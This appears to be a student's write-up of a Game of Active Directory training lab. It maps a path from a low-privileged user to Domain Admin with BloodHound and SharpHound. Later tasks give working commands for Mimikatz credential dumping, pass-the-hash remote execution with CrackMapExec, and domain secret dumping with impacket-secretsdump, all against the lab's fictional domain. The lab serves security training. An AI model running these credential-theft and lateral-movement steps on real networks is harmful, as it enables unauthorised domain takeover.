## Lab Overview

In this hands-on lab, you will explore the Game of Active Directory (GOAD) using BloodHound and SharpHound, tools that attackers use to enumerate and abuse Active Directory trust relationships. You’ll operate from the perspective of a low-privileged user and attempt to uncover the shortest and most viable path to Domain Admin — much like how an ambitious lord might plot a path to the throne in Westeros.
You will begin by collecting relationship data within the GOAD domain using SharpHound. Then, you will import and analyze the data using BloodHound’s graph interface, uncovering hidden privilege escalation paths, including group memberships, ACLs, and active sessions.

## Task 1 - Install and Deploy BloodHound

1. Make sure that you have all the domains added to your ‘hosts’ file in attacking machine (kali)

![image](https://github.com/user-attachments/assets/250fd365-428b-4dc2-8deb-01de6592b35a)

2. Then install docker

```
sudo apt install -y docker.io docker-compose
```

3. Installing bloodhound

```
wget https://github.com/SpecterOps/bloodhound-cli/releases/latest/download/bloodhound-cli-linux-amd64.tar.gz

tar -xvzf bloodhound-cli-linux-amd64.tar.gz

sudo ./bloodhound-cli install
```

Once the installation is complete, you can access the BloodHound UI at the URL below using the information you found at the end of the installation process.

```
http://127.0.0.1:8080/ui/login
```

You will be prompted to login and if you forgot your password you can run the following command: 

![image](https://github.com/user-attachments/assets/b80f41d6-0d97-4d86-a522-57206bbc55a1)

Once logged in your will be prompted to change password. Change your password then move onto next task

## Task 2 - Collecting and Ingesting Data

You can check an Attack path using the GOAD Mind Map, but for now, let’s try to get from Brandon.stark to Domain admin. 

1. Go over to Download Collect on the left panel: 

![image](https://github.com/user-attachments/assets/9163c792-c350-42bd-8d99-714072afa9af)

2. Then download sharphound collect: 

![image](https://github.com/user-attachments/assets/13101eb5-2ff6-4b47-b1cb-e0ad3ff8c3c5)

3. Next we want to get this sharphound.exe over to our windows vm (SRV02). To do that I ran the following commands:

```
# Unzip file
7z x sharphound-v2.6.5.zip

#Move over to working directory
cp SharpHound* lab13

#Start local python server
Python3- m http.server
```

**NOTE:** At this point I had to completely revert all my GOAD VMs in my environment in order to login as brandon.stark

4. Then I went over to my windows machine SRV02 and browsed to my kali address and snagged all the sharphound files

![image](https://github.com/user-attachments/assets/7eabb354-1e68-44b5-994b-aea8d0e7cc86)

5. Then on our windows machine we want to open up command prompt and run the ‘sharphound.exe’

![image](https://github.com/user-attachments/assets/0f440981-1cd5-4011-a3e9-7dbc7ca4ce74)

![image](https://github.com/user-attachments/assets/de0b11be-ba20-43a3-b7c7-635a8db9cfe4)

6. This will create a Zip file with all the information about the domain that Sharphound was able to collect. Use Scp or whatever you like to copy this file back to your Kali System

![image](https://github.com/user-attachments/assets/dac85718-33d7-4843-a307-bbcda8c4d501)

```
scp "C:\Users\brandon.stark\Downloads\2025xyz_BloodHound.zip" vagrant@192.168.56.50:/home/vagrant/Downloads/lab13/
```

![image](https://github.com/user-attachments/assets/68fbc30e-020c-46cc-b34f-bcb20b5b8aa0)

Now we have this file on our kali machine

7. Now, go back to the main page and click on the “start by uploading your data” so you can load the zip file to your Bloodhound for ingestion.

![image](https://github.com/user-attachments/assets/59a3418a-8a2b-4fbc-9bf0-7f8c4665940a)

8. Click on ‘Upload File(s)’ then browse to your bloodhound .zip file: 

![image](https://github.com/user-attachments/assets/d9971e79-469e-44e5-9145-a60c5063b8c5)

![image](https://github.com/user-attachments/assets/fa0e336e-89d4-4d0c-ab06-315280d4b090)

This went by fast for me but could take some time 

## Task 3 - Finding Path to Domain Admins

1. Goto Explorer and use the user brandon.stark and search for the path to Domain Adamins. We are going to assume this is our starting point.

![image](https://github.com/user-attachments/assets/80d4e564-a66d-424b-b0ac-042075f655dd)

2. You will see that it is capable of RDP access to the next system. So, let us go ahead and test if we can RDP into those systems:

* To Test RDP in the winterfell path:

```
xfreerdp3 /u:brandon.stark /p:iseedeadpeople /v:winterfell.north.sevenkingdoms.local
```

![image](https://github.com/user-attachments/assets/a84ce5ef-5c4b-4b12-a72f-098274cab346)

![image](https://github.com/user-attachments/assets/bde6593c-7bf8-48a8-9d68-db916eca3be9)

* To test RDP path to Castle Black

```
xfreerdp3 /u:brandon.stark /p:iseedeadpeople /v:castelblack.north.sevenkingdoms.local
```

![image](https://github.com/user-attachments/assets/ed6a4f02-b94a-4c3e-9352-90b410fd19fe)

Assuming we know that catelyn.stark has local admin, we can use her account to dump the cached credentials

## Task #4 - Credentials Dumping and Abusing

1. Download Mimikatz to our target (SRV02). I did this by simply creating a local web server on my kali where I had my mimikatz executable stored then browsed to. 

2. Then run mimikatz by elevating a powershell terminal using catelyn.stark.

![image](https://github.com/user-attachments/assets/94029812-a7b8-4a40-92f4-c2d2e6ef9988)

3. then make sure you start the logging of Mimikatz (generates a log with the results)

![image](https://github.com/user-attachments/assets/25dc50e1-8a12-41d9-9714-a2fb1bf31b20)

4. Then run the following: 

```
Sekurlsa::logonpasswords
```

5. Take notes from our output.txt file: 

![image](https://github.com/user-attachments/assets/5441e47a-3bb6-41fc-95b5-b843fd5a9017)

![image](https://github.com/user-attachments/assets/9d2e23e3-d936-42d8-9787-0b0a2ae5df6e)

![image](https://github.com/user-attachments/assets/54f7aa4d-9862-4569-be28-edc9ca5b8d0d)

If you go back to the map in Bloodhound, you will see that the user robb.stark has Domain Access to the kingdom. Therefore, we can use the NTLM Hash for robb.stark to dump DC passwords. But before we do that, let’s prove our theory by using CrackMapExec to run commands remotely and seeing if we truly have pwned the domain. This can be done using the two commands below.

6. Check if we have pwned the domain: 

```
crackmapexec smb north.sevenkingdoms.local -u robb.stark -H :robb-hash-value-here -d north.sevenkingdoms.local
```

![image](https://github.com/user-attachments/assets/5ad6f46d-5bfb-404f-b6d6-d7bacea823d4)

7. Now lets try running a remote command: 

```
crackmapexec smb north.sevenkingdoms.local -u robb.stark -H :robb-hash-value-here -d north.sevenkingdoms.local -x ipconfig
```

![image](https://github.com/user-attachments/assets/8198e4ab-5390-4ef1-88f3-397b12b1759c)

8. Next we can dump credentials using the following command: 

```
impacket-secretdump north.sevenkingdoms.local/robb.stark@north.sevenkingdoms.local -hashes ‘:robb-hash-here’
```

![image](https://github.com/user-attachments/assets/a64141b6-6888-4394-9cc9-2cb9120699dd)

![image](https://github.com/user-attachments/assets/546e9bbb-2a09-49b7-9060-8f9b0f778fd3)

![image](https://github.com/user-attachments/assets/841beb94-f2e4-4321-832f-379a30b43570)


## Task 5 - Reflection

This lab helped me understand how attackers can go from a regular domain user to getting full control of a network using tools like SharpHound and Bloodhound. I learned how to collect data from a Windows server using SharpHound, move it to my kali machine and then load it into BloodHound to see how different users and groups are connected. One thing that went well was finding a path from a low-privileged user to Domain Admin, which showed us how easy it can be to move through a network if someone's permissions aren’t set up correctly. 

I did run into a couple issues, like using the wrong command flags when trying to dump hashes with the ‘impacket-secretsdump’. Figuring out how to fix that helped me understand the tools a little bit better. I also had to revert all my GOAD VMs to their base snapshots in order to be able to log into a brandon.stark. Overall, this lab taught me an interesting way on how attacks can find weak spots in a network. 